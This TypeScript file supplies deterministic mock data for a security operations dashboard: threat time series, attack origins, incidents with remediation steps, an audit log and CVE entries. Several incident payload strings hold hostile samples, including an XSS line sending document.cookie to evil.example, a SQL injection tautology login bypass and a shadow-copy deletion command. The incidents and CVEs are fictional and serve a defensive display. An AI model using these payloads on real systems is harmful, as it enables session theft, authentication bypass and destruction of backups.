/**
 * Deterministic mock data for the SOC dashboard. Everything is generated
 * from fixed seeds / literal tables so server render and client hydration
 * always agree (no Math.random at module scope).
 */

export type Severity = "critical" | "high" | "medium" | "low";
export type IncidentStatus = "open" | "investigating" | "resolved" | "blocked";
export type TimeRange = "24h" | "7d" | "30d" | "90d";

export const TIME_RANGES: TimeRange[] = ["24h", "7d", "30d", "90d"];

export const SEVERITY_META: Record<
  Severity,
  { label: string; color: string; tw: string; borderTw: string; bgTw: string }
> = {
  critical: {
    label: "Critical",
    color: "#ef4444",
    tw: "text-[#ef4444]",
    borderTw: "border-[#ef4444]/40",
    bgTw: "bg-[#ef4444]/10",
  },
  high: {
    label: "High",
    color: "#f59e0b",
    tw: "text-[#f59e0b]",
    borderTw: "border-[#f59e0b]/40",
    bgTw: "bg-[#f59e0b]/10",
  },
  medium: {
    label: "Medium",
    color: "#3b82f6",
    tw: "text-[#3b82f6]",
    borderTw: "border-[#3b82f6]/40",
    bgTw: "bg-[#3b82f6]/10",
  },
  low: {
    label: "Low",
    color: "#8b5cf6",
    tw: "text-[#8b5cf6]",
    borderTw: "border-[#8b5cf6]/40",
    bgTw: "bg-[#8b5cf6]/10",
  },
};

export const STATUS_META: Record<
  IncidentStatus,
  { label: string; tw: string; dotTw: string }
> = {
  open: { label: "Open", tw: "text-[#ef4444]", dotTw: "bg-[#ef4444]" },
  investigating: { label: "Investigating", tw: "text-[#f59e0b]", dotTw: "bg-[#f59e0b]" },
  resolved: { label: "Resolved", tw: "text-[#10b981]", dotTw: "bg-[#10b981]" },
  blocked: { label: "IP Blocked", tw: "text-[#06b6d4]", dotTw: "bg-[#06b6d4]" },
};

/* ── Seeded PRNG (mulberry32) — identical output on server and client ── */
function mulberry32(seed: number) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

/* ── Threat activity time series ─────────────────────────────────────── */
export interface SeriesPoint {
  label: string;
  blocked: number;
  suspicious: number;
  critical: number;
}

const RANGE_CONF: Record<TimeRange, { points: number; seed: number; unit: string }> = {
  "24h": { points: 24, seed: 11, unit: "h" },
  "7d": { points: 28, seed: 22, unit: "6h" },
  "30d": { points: 30, seed: 33, unit: "d" },
  "90d": { points: 45, seed: 44, unit: "2d" },
};

function buildSeries(range: TimeRange): SeriesPoint[] {
  const { points, seed } = RANGE_CONF[range];
  const rnd = mulberry32(seed);
  const now = new Date("2026-12-20T12:00:00Z");
  const stepMs =
    range === "24h"
      ? 36e5
      : range === "7d"
        ? 6 * 36e5
        : range === "30d"
          ? 864e5
          : 2 * 864e5;
  const out: SeriesPoint[] = [];
  for (let i = points - 1; i >= 0; i--) {
    const d = new Date(now.getTime() - i * stepMs);
    const wave = Math.sin((points - i) / 3.1) * 0.28 + 1;
    const blocked = Math.round((950 + rnd() * 780) * wave);
    const suspicious = Math.round((260 + rnd() * 310) * wave);
    const critical = Math.max(1, Math.round((6 + rnd() * 21) * wave));
    const label =
      range === "24h"
        ? `${String(d.getUTCHours()).padStart(2, "0")}:00`
        : range === "7d"
          ? `${d.toLocaleString("en", { month: "short", day: "numeric", timeZone: "UTC" })} ${String(d.getUTCHours()).padStart(2, "0")}h`
          : d.toLocaleString("en", { month: "short", day: "numeric", timeZone: "UTC" });
    out.push({ label, blocked, suspicious, critical });
  }
  return out;
}

const seriesCache: Partial<Record<TimeRange, SeriesPoint[]>> = {};
export function getSeries(range: TimeRange): SeriesPoint[] {
  if (!seriesCache[range]) seriesCache[range] = buildSeries(range);
  return seriesCache[range];
}

/* ── KPI strip ───────────────────────────────────────────────────────── */
export interface Kpi {
  id: string;
  label: string;
  value: string;
  unit?: string;
  trendPct: number;
  trendGood: boolean;
  hint: string;
  icon: "threat" | "clock" | "endpoint" | "shield" | "blocked";
}

export function getKpis(range: TimeRange): Kpi[] {
  const s = getSeries(range);
  const crit = s.reduce((a, p) => a + p.critical, 0);
  const blocked = s.reduce((a, p) => a + p.blocked, 0);
  const mult = range === "24h" ? 1 : range === "7d" ? 3.4 : range === "30d" ? 9.1 : 21.7;
  return [
    {
      id: "threats",
      label: "Active Threats",
      value: String(Math.max(3, Math.round(crit / Math.max(1, s.length / 4)))),
      trendPct: range === "90d" ? -8.2 : 12.4,
      trendGood: range === "90d",
      hint: "critical alerts in window",
      icon: "threat",
    },
    {
      id: "mttd",
      label: "Mean Time to Detect",
      value: range === "24h" ? "4m 12s" : range === "7d" ? "4m 47s" : "5m 03s",
      trendPct: -14.6,
      trendGood: true,
      hint: "MTTD · target < 6m",
      icon: "clock",
    },
    {
      id: "endpoints",
      label: "Protected Endpoints",
      value: "1,247",
      unit: "/ 1,263",
      trendPct: 1.2,
      trendGood: true,
      hint: "assets online · 16 quarantined",
      icon: "endpoint",
    },
    {
      id: "posture",
      label: "Security Posture",
      value: "86",
      unit: "/100",
      trendPct: 3.5,
      trendGood: true,
      hint: "vuln score · grade A-",
      icon: "shield",
    },
    {
      id: "blocked",
      label: "Attacks Blocked",
      value: blocked.toLocaleString("en-US"),
      trendPct: 6.8,
      trendGood: true,
      hint: `across last ${range}`,
      icon: "blocked",
    },
  ];
}

/* ── Alert severity breakdown (donut) ────────────────────────────────── */
export function getSeverityBreakdown(range: TimeRange) {
  const base =
    range === "24h"
      ? { critical: 14, high: 37, medium: 82, low: 129 }
      : range === "7d"
        ? { critical: 61, high: 174, medium: 396, low: 610 }
        : range === "30d"
          ? { critical: 244, high: 703, medium: 1581, low: 2412 }
          : { critical: 702, high: 2088, medium: 4690, low: 7134 };
  const total = base.critical + base.high + base.medium + base.low;
  return { ...base, total };
}

/* ── Top attack vectors (horizontal bars) ────────────────────────────── */
const VECTOR_BASE: { name: string; value: number }[] = [
  { name: "SQL Injection", value: 4820 },
  { name: "Brute Force", value: 4115 },
  { name: "Phishing", value: 3372 },
  { name: "DDoS", value: 2640 },
  { name: "XSS", value: 1985 },
  { name: "Malware", value: 1377 },
];

export function getAttackVectors(range: TimeRange) {
  const f = range === "24h" ? 0.07 : range === "7d" ? 0.31 : range === "30d" ? 1 : 2.9;
  return VECTOR_BASE.map((v) => ({ ...v, value: Math.round(v.value * f) }));
}

/* ── Risk matrix (likelihood × impact) ───────────────────────────────── */
export const RISK_AXES = ["Rare", "Unlikely", "Possible", "Likely", "Almost Certain"];
export const IMPACT_AXES = ["Negligible", "Minor", "Moderate", "Major", "Severe"];
/** Cell value = count of assets/risks in that bucket (0–17). */
export const RISK_MATRIX: number[][] = [
  [0, 1, 2, 3, 5],
  [1, 2, 4, 6, 8],
  [2, 4, 7, 9, 12],
  [3, 6, 9, 13, 15],
  [5, 8, 12, 15, 17],
];

export function riskCellColor(v: number): string {
  if (v >= 13) return "#ef4444";
  if (v >= 9) return "#f59e0b";
  if (v >= 5) return "#3b82f6";
  if (v >= 2) return "#06b6d4";
  return "#1f2430";
}

/* ── Global threat map ───────────────────────────────────────────────── */
export interface AttackOrigin {
  id: string;
  city: string;
  country: string;
  lat: number;
  lng: number;
  attacks: number;
  severity: Severity;
}

export const ATTACK_ORIGINS: AttackOrigin[] = [
  { id: "o1", city: "Moscow", country: "RU", lat: 55.75, lng: 37.62, attacks: 18420, severity: "critical" },
  { id: "o2", city: "Beijing", country: "CN", lat: 39.9, lng: 116.4, attacks: 15210, severity: "critical" },
  { id: "o3", city: "São Paulo", country: "BR", lat: -23.55, lng: -46.63, attacks: 9140, severity: "high" },
  { id: "o4", city: "Lagos", country: "NG", lat: 6.52, lng: 3.38, attacks: 6480, severity: "high" },
  { id: "o5", city: "Amsterdam", country: "NL", lat: 52.37, lng: 4.9, attacks: 5890, severity: "medium" },
  { id: "o6", city: "Hanoi", country: "VN", lat: 21.03, lng: 105.85, attacks: 4730, severity: "high" },
  { id: "o7", city: "Phoenix", country: "US", lat: 33.45, lng: -112.07, attacks: 3960, severity: "medium" },
  { id: "o8", city: "Seoul", country: "KR", lat: 37.57, lng: 126.98, attacks: 2870, severity: "low" },
  { id: "o9", city: "Frankfurt", country: "DE", lat: 50.11, lng: 8.68, attacks: 2410, severity: "low" },
  { id: "o10", city: "Jakarta", country: "ID", lat: -6.21, lng: 106.85, attacks: 1985, severity: "medium" },
];

/* ── Incidents (live table + drawer) ─────────────────────────────────── */
export interface Incident {
  id: string;
  timestamp: string;
  severity: Severity;
  event: string;
  sourceIp: string;
  geo: string;
  targetAsset: string;
  status: IncidentStatus;
  vector: string;
  cve?: string;
  payload: string;
  remediation: string[];
}

export const INCIDENTS: Incident[] = [
  {
    id: "INC-88214",
    timestamp: "2026-12-20 11:58:04",
    severity: "critical",
    event: "Ransomware canary file modified on file server",
    sourceIp: "185.220.101.47",
    geo: "Moscow, RU",
    targetAsset: "fs-prod-03.corp.local",
    status: "open",
    vector: "Malware",
    cve: "CVE-2026-10392",
    payload:
      "POST /rpc/api?method=changePassword HTTP/1.1\nHost: fs-prod-03.corp.local\nUser-Agent: python-requests/2.31.0\n\n{\"user\":\"svc_backup\",\"new\":\"Xr7!qP2#mZ9vLc4\"}\n\n[edr] canary \\share\\finance\\Q4_report.docx modified — shadow copies deleted 3s later (vssadmin delete shadows /for=C)",
    remediation: [
      "Isolate fs-prod-03 from the network immediately (EDR network containment).",
      "Disable the svc_backup account and rotate its managed service password.",
      "Hunt for lateral movement: RDP/SMB sessions from 185.220.101.47 in the last 30 min.",
      "Restore from the immutable backup taken 2026-12-20 06:00 UTC.",
    ],
  },
  {
    id: "INC-88213",
    timestamp: "2026-12-20 11:52:41",
    severity: "critical",
    event: "SQL injection probe succeeded on login endpoint",
    sourceIp: "45.155.205.99",
    geo: "Amsterdam, NL",
    targetAsset: "api.kaliptosal.com",
    status: "investigating",
    vector: "SQLi",
    cve: "CVE-2026-9911",
    payload:
      "GET /api/v2/login?user=admin'%20OR%20'1'='1'-- HTTP/1.1\nHost: api.kaliptosal.com\nX-Forwarded-For: 45.155.205.99\n\n[ids] tautology-based auth bypass pattern matched (ET POLICY suspicious SQL keyword in URI); response 200 with session cookie issued for user 'admin'",
    remediation: [
      "Force session invalidation for the issued cookie and require re-auth.",
      "Patch ORM layer to parameterize the login query (deploy hotfix).",
      "Add WAF rule: block `' OR` / `--` / `UNION SELECT` in query strings.",
      "Review auth logs for other tautology attempts from this /24.",
    ],
  },
  {
    id: "INC-88211",
    timestamp: "2026-12-20 11:47:19",
    severity: "high",
    event: "Brute-force burst against SSH — 312 attempts / 60s",
    sourceIp: "103.152.44.18",
    geo: "Hanoi, VN",
    targetAsset: "bastion-01.corp.local",
    status: "blocked",
    vector: "Brute Force",
    payload:
      "412 × SSH password auth failures from 103.152.44.18 (60s window)\nusers tried: root, admin, ubuntu, deploy, git, postgres\nfail2ban jail sshd triggered → nftables drop set add 103.152.44.18",
    remediation: [
      "Keep perimeter block for 72h (auto-expire set).",
      "Confirm key-only auth is enforced on bastion-01 (PasswordAuthentication no).",
      "Check auth.log for any successful auth before the ban.",
    ],
  },
  {
    id: "INC-88209",
    timestamp: "2026-12-20 11:39:55",
    severity: "high",
    event: "Credential stuffing wave on customer portal",
    sourceIp: "91.240.118.172",
    geo: "Kyiv, UA",
    targetAsset: "portal.kaliptosal.com",
    status: "open",
    vector: "Brute Force",
    payload:
      "2,411 POST /auth/login attempts in 12 min from 91.240.118.172\n98.7% password-reuse match against breach corpus (HIBP delta +4,102)\nCAPTCHA bypassed via 14 rotating residential proxies",
    remediation: [
      "Enable progressive account lockout after 5 failed attempts.",
      "Require device-fingerprint challenge for anomalous ASN traffic.",
      "Notify affected accounts with forced password reset (17 matched).",
    ],
  },
  {
    id: "INC-88207",
    timestamp: "2026-12-20 11:31:02",
    severity: "medium",
    event: "XSS payload reflected in search results page",
    sourceIp: "194.26.29.156",
    geo: "Frankfurt, DE",
    targetAsset: "www.kaliptosal.com",
    status: "investigating",
    vector: "XSS",
    payload:
      "GET /search?q=<script>fetch('//evil.example/c?'+document.cookie)</script> HTTP/1.1\n[wapiti] reflected input in <h1> without encoding — payload echoed verbatim, CSP blocks execution (script-src 'self')",
    remediation: [
      "Apply output encoding on the search template <h1> binding.",
      "Keep CSP report-only logging on for 7 days to confirm no bypass.",
      "Add regression test to the template unit suite.",
    ],
  },
  {
    id: "INC-88204",
    timestamp: "2026-12-20 11:22:47",
    severity: "medium",
    event: "Anomalous data transfer — 2.4 GB egress to unknown ASN",
    sourceIp: "172.16.4.55",
    geo: "Internal workstation",
    targetAsset: "WKS-2291.corp.local",
    status: "open",
    vector: "Exfiltration",
    payload:
      "172.16.4.55 → 198.51.100.77:443  2.41 GB in 26 min (baseline 40 MB/day)\nSNI: sync-storage[.]top (registered 6d ago,Namecheap)\nprocess: powershell.exe -enc SQBFAFgA...",
    remediation: [
      "Snapshot the workstation and run offline EDR scan.",
      "Block sync-storage[.]top at proxy + DNS sinkhole.",
      "Decode the PowerShell command block and scope the C2.",
    ],
  },
  {
    id: "INC-88202",
    timestamp: "2026-12-20 11:14:33",
    severity: "low",
    event: "Port scan detected from research ASN",
    sourceIp: "203.0.113.88",
    geo: "Singapore, SG",
    targetAsset: "dmz-subnet-01",
    status: "resolved",
    vector: "Recon",
    payload:
      "SYN sweep across 1–65535 on 8 targets (2.1k pkt/s)\nASN203.0.113.0/24 marked as 'known scanner range' — courtesy notice sent",
    remediation: ["No action required — informational, auto-resolved after 24h quiet."],
  },
  {
    id: "INC-88199",
    timestamp: "2026-12-20 11:02:18",
    severity: "critical",
    event: "Exposed admin panel found on internet-facing host",
    sourceIp: "192.0.2.51",
    geo: "Scanner, US",
    targetAsset: "legacy-crm-02.corp.local",
    status: "investigating",
    vector: "Exposure",
    payload:
      "Shodan index #3391287: port 8080 open → /wp-admin/ (WordPress 5.8.1)\nno auth challenge observed on /wp-login.php · 3 known CVEs applicable",
    remediation: [
      "Pull legacy-crm-02 behind VPN immediately.",
      "Upgrade or decommission WordPress 5.8.1 (EOL since 2024).",
      "Rotate any credentials historically entered on that host.",
    ],
  },
  {
    id: "INC-88196",
    timestamp: "2026-12-20 10:51:09",
    severity: "high",
    event: "Phishing kit hosted on compromised vendor site",
    sourceIp: "172.67.14.203",
    geo: "Cloudflare edge, US",
    targetAsset: "vendors.northwind-supply.com",
    status: "open",
    vector: "Phishing",
    payload:
      "lookalike login: hxxps://northwind-supply[.]com/office365/verify.php\nharvests O365 creds + MFA push spam to 42 employees (reported by 6)\nkit fingerprint: evilginx2 v4.2 (reverse-proxy phish)",
    remediation: [
      "Revoke active sessions for all 42 targeted mailboxes.",
      "Block the URL at proxy + mail gateway (already in blocklist).",
      "Enforce number-matching for MFA approvals (anti-push-fatigue).",
    ],
  },
  {
    id: "INC-88193",
    timestamp: "2026-12-20 10:44:52",
    severity: "medium",
    event: "DNS tunneling pattern on outbound queries",
    sourceIp: "172.16.9.14",
    geo: "Internal server",
    targetAsset: "app-node-07.corp.local",
    status: "investigating",
    vector: "C2",
    payload:
      "1,908 TXT queries to *.data.exfil-cdn[.]io in 4h\nentropy avg 4.7/char, subdomain labels 28–42 chars (tunnel signature)\nprocess: python3 /opt/etl/sync.py (unsigned, modified 11-18)",
    remediation: [
      "Quarantine app-node-07 and diff sync.py against git baseline.",
      "Sinkhole exfil-cdn[.]io and alert on further TXT entropy spikes.",
      "Deploy DNS filtering policy: block TXT to unknown domains.",
    ],
  },
  {
    id: "INC-88190",
    timestamp: "2026-12-20 10:33:27",
    severity: "low",
    event: "Outdated TLS cipher offered on marketing site",
    sourceIp: "—",
    geo: "Configuration drift",
    targetAsset: "www.kaliptosal.com",
    status: "resolved",
    vector: "Misconfig",
    payload:
      "TLS_RSA_WITH_AES_128_CBC_SHA accepted on :443 (PCI DSS 3.2.1 disallows)\nscan: testssl.sh 3.0 · grade dropped A → A-",
    remediation: ["Cipher suite updated in edge config; re-scan scheduled 2026-12-21."],
  },
  {
    id: "INC-88187",
    timestamp: "2026-12-20 10:21:14",
    severity: "high",
    event: "Privilege escalation attempt via vulnerable kernel module",
    sourceIp: "172.16.2.90",
    geo: "Internal jump host",
    targetAsset: "jump-02.corp.local",
    status: "open",
    vector: "Lateral Movement",
    cve: "CVE-2025-38236",
    payload:
      "user 'contractor3' executed ./pwnkit-scan (overlayfs CVE-2025-38236 probe)\ndmesg: 'overlayfs: failed to clone file' — exploit FAILED but binary present\nsudo -l: contractor3 has NOPASSWD on /usr/bin/backup.sh",
    remediation: [
      "Remove contractor3's NOPASSWD sudoers entry.",
      "Patch kernel to ≥6.9.8 across the jump pool.",
      "Review all activity by contractor3 in the last 72h.",
    ],
  },
  {
    id: "INC-88184",
    timestamp: "2026-12-20 10:09:41",
    severity: "medium",
    event: "Impossible travel login — Amsterdam → Sydney in 11 min",
    sourceIp: "45.83.64.12",
    geo: "Sydney, AU",
    targetAsset: "IdP / Okta",
    status: "resolved",
    vector: "Account Takeover",
    payload:
      "user j.meyer@corp.local: NL login 09:58 UTC, AU login 10:09 UTC\nsecond factor: Okta Verify push APPROVED (device new to user)\nvelocity check triggered → step-up MFA enforced on next request",
    remediation: [
      "Confirmed with user via out-of-band call — travel was legitimate.",
      "Keep step-up MFA on the account for 14 days.",
    ],
  },
  {
    id: "INC-88181",
    timestamp: "2026-12-20 09:58:03",
    severity: "critical",
    event: "C2 beacon — periodic HTTPS callbacks every 60s ±3s",
    sourceIp: "172.16.7.31",
    geo: "Internal build agent",
    targetAsset: "ci-runner-11.corp.local",
    status: "open",
    vector: "C2",
    cve: "CVE-2026-4471",
    payload:
      "GET /pixel.gif?id=HWID-7731 HTTP/1.1 → 45.77.99.201:443\njitter 4.9% · JA3 a0e1f2… (Cobalt Strike default profile)\nprocess lineage: npm install → postinstall.js → sh (deleted)",
    remediation: [
      "Isolate ci-runner-11 and rotate its CI registry token.",
      "Re-image from golden template; audit all jobs it executed today.",
      "Block 45.77.99.201 at egress + deploy JA3 alerting.",
    ],
  },
];

/* ── Audit log ───────────────────────────────────────────────────────── */
export interface AuditEntry {
  id: string;
  timestamp: string;
  actor: string;
  action: string;
  resource: string;
  ip: string;
  result: "success" | "failure" | "denied";
}

export const AUDIT_LOG: AuditEntry[] = [
  { id: "a01", timestamp: "2026-12-20 11:59:12", actor: "sokun@corp.local", action: "auth.login", resource: "admin-console", ip: "10.12.4.8", result: "success" },
  { id: "a02", timestamp: "2026-12-20 11:57:48", actor: "svc_edr", action: "isolate.host", resource: "fs-prod-03", ip: "10.12.9.1", result: "success" },
  { id: "a03", timestamp: "2026-12-20 11:55:02", actor: "unknown", action: "auth.login", resource: "vpn-gw-01", ip: "103.152.44.18", result: "failure" },
  { id: "a04", timestamp: "2026-12-20 11:52:44", actor: "waf-engine", action: "rule.block", resource: "api.kaliptosal.com", ip: "45.155.205.99", result: "success" },
  { id: "a05", timestamp: "2026-12-20 11:49:31", actor: "dana.k@corp.local", action: "policy.update", resource: "egress-denylist", ip: "10.12.4.22", result: "success" },
  { id: "a06", timestamp: "2026-12-20 11:45:19", actor: "contractor3", action: "sudo.exec", resource: "/usr/bin/backup.sh", ip: "172.16.2.90", result: "success" },
  { id: "a07", timestamp: "2026-12-20 11:41:57", actor: "contractor3", action: "sudo.exec", resource: "/usr/bin/vim", ip: "172.16.2.90", result: "denied" },
  { id: "a08", timestamp: "2026-12-20 11:38:10", actor: "ci-runner-11", action: "token.use", resource: "npm-registry", ip: "172.16.7.31", result: "success" },
  { id: "a09", timestamp: "2026-12-20 11:33:26", actor: "dora.m@corp.local", action: "secret.read", resource: "RESEND_API_KEY", ip: "10.12.4.31", result: "success" },
  { id: "a10", timestamp: "2026-12-20 11:29:55", actor: "backup-job", action: "snapshot.create", resource: "db-primary", ip: "10.12.9.7", result: "success" },
  { id: "a11", timestamp: "2026-12-20 11:24:41", actor: "j.meyer@corp.local", action: "auth.login", resource: "IdP / Okta", ip: "45.83.64.12", result: "success" },
  { id: "a12", timestamp: "2026-12-20 11:19:08", actor: "scanner-ext", action: "port.scan", resource: "dmz-subnet-01", ip: "203.0.113.88", result: "denied" },
  { id: "a13", timestamp: "2026-12-20 11:12:33", actor: "sokun@corp.local", action: "waf.rule.create", resource: "sqli-auth-bypass", ip: "10.12.4.8", result: "success" },
  { id: "a14", timestamp: "2026-12-20 11:06:19", actor: "system", action: "key.rotate", resource: "SESSION_SECRET", ip: "127.0.0.1", result: "success" },
  { id: "a15", timestamp: "2026-12-20 10:58:47", actor: "unknown", action: "auth.mfa", resource: "IdP / Okta", ip: "91.240.118.172", result: "failure" },
  { id: "a16", timestamp: "2026-12-20 10:51:12", actor: "mail-gw", action: "phish.report", resource: "northwind-supply[.]com", ip: "172.67.14.203", result: "success" },
];

/* ── CVE feed ────────────────────────────────────────────────────────── */
export interface Cve {
  id: string;
  title: string;
  severity: Severity;
  cvss: number;
  asset: string;
  published: string;
  status: "patched" | "patch-pending" | "open";
}

export const CVES: Cve[] = [
  { id: "CVE-2026-10392", title: "Backup agent RCE via crafted RPC payload", severity: "critical", cvss: 9.8, asset: "fs-prod-03", published: "2026-12-17", status: "open" },
  { id: "CVE-2026-4471", title: "CI runner postinstall script injection", severity: "critical", cvss: 9.1, asset: "ci-runner-11", published: "2026-12-12", status: "patch-pending" },
  { id: "CVE-2026-9911", title: "ORM login query tautology bypass", severity: "high", cvss: 8.6, asset: "api.kaliptosal.com", published: "2026-12-09", status: "patch-pending" },
  { id: "CVE-2025-38236", title: "Overlayfs privilege escalation (kernel)", severity: "high", cvss: 7.8, asset: "jump-02", published: "2026-11-30", status: "open" },
  { id: "CVE-2026-27104", title: "Nginx range-filter memory disclosure", severity: "medium", cvss: 6.5, asset: "edge-proxy-pool", published: "2026-11-21", status: "patched" },
  { id: "CVE-2026-18820", title: "JWT kid path traversal (auth lib)", severity: "medium", cvss: 6.1, asset: "portal.kaliptosal.com", published: "2026-11-08", status: "patched" },
  { id: "CVE-2026-09977", title: "Prototype pollution in bundler dev server", severity: "low", cvss: 4.3, asset: "dev-workstations", published: "2026-10-27", status: "patched" },
  { id: "CVE-2026-33551", title: "Verbose error pages leak internal paths", severity: "low", cvss: 3.7, asset: "legacy-crm-02", published: "2026-10-15", status: "open" },
];

/* ── Notification bell feed ──────────────────────────────────────────── */
export const NOTIFICATIONS = [
  { id: "n1", title: "Critical: C2 beacon on ci-runner-11", time: "2m ago", sev: "critical" as Severity },
  { id: "n2", title: "SQLi probe succeeded on /api/v2/login", time: "7m ago", sev: "critical" as Severity },
  { id: "n3", title: "fail2ban blocked 103.152.44.18", time: "11m ago", sev: "high" as Severity },
  { id: "n4", title: "Weekly posture report ready (86/100)", time: "1h ago", sev: "low" as Severity },
];

/* ── Search index ────────────────────────────────────────────────────── */
export interface SearchHit {
  kind: "incident" | "cve" | "log" | "asset";
  id: string;
  label: string;
  sub: string;
}

export const SEARCH_INDEX: SearchHit[] = [
  ...INCIDENTS.map((i) => ({
    kind: "incident" as const,
    id: i.id,
    label: `${i.id} · ${i.event}`,
    sub: `${i.sourceIp} → ${i.targetAsset}`,
  })),
  ...CVES.map((c) => ({
    kind: "cve" as const,
    id: c.id,
    label: `${c.id} · ${c.title}`,
    sub: `CVSS ${c.cvss} · ${c.asset}`,
  })),
  ...AUDIT_LOG.map((a) => ({
    kind: "log" as const,
    id: a.id,
    label: `${a.actor} → ${a.action}`,
    sub: `${a.resource} · ${a.ip}`,
  })),
  ...ATTACK_ORIGINS.map((o) => ({
    kind: "asset" as const,
    id: o.id,
    label: `Attack source · ${o.city}, ${o.country}`,
    sub: `${o.attacks.toLocaleString("en-US")} events · ${o.severity}`,
  })),
];

/* ── Network + IAM + Settings mock ───────────────────────────────────── */
export const TRAFFIC_SERIES = [
  { label: "00:00", ingress: 412, egress: 288 },
  { label: "03:00", ingress: 356, egress: 241 },
  { label: "06:00", ingress: 501, egress: 330 },
  { label: "09:00", ingress: 874, egress: 602 },
  { label: "12:00", ingress: 968, egress: 671 },
  { label: "15:00", ingress: 921, egress: 640 },
  { label: "18:00", ingress: 743, egress: 512 },
  { label: "21:00", ingress: 588, egress: 397 },
];

export const IAM_USERS = [
  { user: "sokun@corp.local", role: "Security Admin", mfa: true, last: "11:59 today", risk: "low" as Severity },
  { user: "dana.k@corp.local", role: "SOC Analyst", mfa: true, last: "11:45 today", risk: "low" as Severity },
  { user: "j.meyer@corp.local", role: "Engineer", mfa: true, last: "10:09 today", risk: "medium" as Severity },
  { user: "contractor3", role: "Vendor · limited", mfa: false, last: "11:41 today", risk: "high" as Severity },
  { user: "svc_backup", role: "Service account", mfa: false, last: "11:58 today", risk: "critical" as Severity },
  { user: "dora.m@corp.local", role: "Marketing", mfa: true, last: "11:33 today", risk: "low" as Severity },
];

export const API_KEYS = [
  { name: "SIEM ingest", prefix: "sk_live_8f3a…c21", scopes: "events:write", created: "2026-08-02", status: "active" },
  { name: "WAF push", prefix: "sk_live_2b91…9de", scopes: "rules:write", created: "2026-09-14", status: "active" },
  { name: "Legacy backup", prefix: "sk_live_d40c…1a7", scopes: "events:read", created: "2025-11-30", status: "rotating" },
];

/* ── Small shared helpers ────────────────────────────────────────────── */
export function cn(...parts: (string | false | null | undefined)[]): string {
  return parts.filter(Boolean).join(" ");
}
